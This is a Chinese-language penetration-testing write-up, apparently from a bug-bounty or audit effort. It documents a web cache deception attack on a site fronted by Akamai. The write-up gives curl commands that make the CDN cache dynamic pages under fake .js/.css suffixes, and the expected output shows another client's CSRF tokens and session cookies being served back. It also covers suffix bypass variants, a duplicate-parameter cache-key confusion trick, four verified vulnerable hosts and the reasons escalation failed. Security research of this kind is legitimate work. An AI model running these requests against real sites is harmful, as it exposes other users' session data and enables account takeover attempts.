# Akamai 静态后缀缓存欺骗：动态页会话级 CSRF token 跨客户端回放

## 适用面
目标前置 Akamai（响应带 `server-timing: cdn-cache; desc=MISS|HIT`），边缘对「URL 以 .js/.css 结尾」的请求一律缓存（覆盖源站 `Cache-Control: no-store`），且缓存键 = 归一化 URL（不含 Cookie，值/存在性都不算，无 `Vary: Cookie`）。
成立后 A 会话生成的动态错误页/壳页（含 masked CSRF token；account 侧首响应还带会话 cookie）会被 B 和匿名客户端原样取回。

## 前置
1. Akamai 边缘存在扩展名缓存规则（先看 server-timing 与 cache-control）。
2. 缓存分片：同一源 /64 内不同 IPv6 /128 共享同一缓存对象；IPv4 与 IPv6 不共享（双向 MISS）。用 `curl -6 --interface` 在同 /64 下换 /128 模拟 A/B。
3. 要泄露「他人」token：受害者必须先顶层导航请求该 .js/.css URL（站点 cookie 为 SameSite=Lax，跨站子资源不带 cookie）。
4. 本机有系统代理必须 `--noproxy '*'`，否则 server-timing 与缓存行为全部失真。

## 复现（替换 <apex>/<host>）
```bash
# A（MISS）：带 A 的合法 CSRF cookie 请求随机 .css
curl -6 --interface <A的IPv6> -D - -H 'Cookie: _csrf-checkout=<A合法值>' \
  'https://secure.<apex>/payment/zzqS5<rand>.css'
# → HTTP/2 404, cache-control: max-age=604800, server-timing: cdn-cache; desc=MISS
#   body 含 <meta name="csrf-token" content="<A的 masked token>">

# B（HIT）：同 /64 下不同 /128，带另一合法 CSRF cookie 请求同一 URL
curl -6 --interface <B的IPv6> -D - -H 'Cookie: _csrf-checkout=<B合法值>' \
  'https://secure.<apex>/payment/zzqS5<rand>.css'
# → 404, desc=HIT, body sha256 与 A 完全相同, meta token 仍是 A 的

# 匿名（HIT）：不带 Cookie
curl -6 --interface <C的IPv6> -D - 'https://secure.<apex>/payment/zzqS5<rand>.css'
# → desc=HIT, 同 sha, 同 token, 无 Set-Cookie
```

## 判据
① 同 URL 第二发 `desc=HIT`；② body sha256 与首响应一致但发起方 cookie 不同；③ 响应无 `Vary: Cookie`。三条同时成立 = 跨客户端 cache deception。

## 已验证的入口形态（同一机制，四宿主）
- `secure.<apex>/payment/<rand>.css` → 404 / 2855B，含 `csrf-token` meta。
- `account.<apex>/sso/login/<rand>.css` → 404 / 14495B，首响应 4×Set-Cookie（含会话 cookie OGMAUTHV1），body `var CSRF_TOKEN='...'`；B 取回 HIT、0 Set-Cookie、token 仍为 A 的会话级值。
- `payment-guide.<apex>/payment-guide/EN/search/<rand>.css?q=visa` → 500 / 54763B，源站头 `no-cache,no-store,must-revalidate` 仍被缓存，含 csrf-token。
- `www.<apex>/site/index/<rand>.js` → 200 SPA 壳，内联配置（如 country）随缓存跨客户端共享。

## 缓存键归一化 / 重复参数混淆
`?a=zzqONE&a=zzqTWO` 与 `?a=zzqTWO&a=zzqONE` 命中同一缓存对象（缓存键把重复参数归并），而源站 PHP last-wins 取值不同 → cache-key 混淆，可污染同一缓存对象的不同语义。追加 `&cb=<rand>` 可强制回源对照。

## 后缀形态与阴性
- 有效：`%3b.js`、`?x=1.js`、路径尾 `/x.css`（均 MISS→HIT，缓存 text/html）。
- 无效：字面 `;.js` 两次均 MISS。

## 失败 / 无法升级的原因
- `POST /payment` 带泄露 token + 任一 cookie → 401 / 2852B：鉴权先于 CSRF，泄露的 token 不能直接做操作验证。
- 未取得已登录会话时，只能证明「token 与 IP 派生 geo 跨客户端可见」，PII/余额级泄露未证实（升级需先拿到受害者已登录会话）。
- 跨 IPv4↔IPv6 缓存不共享；必须同协议族、同 /64 验证，否则必 MISS 假阴性。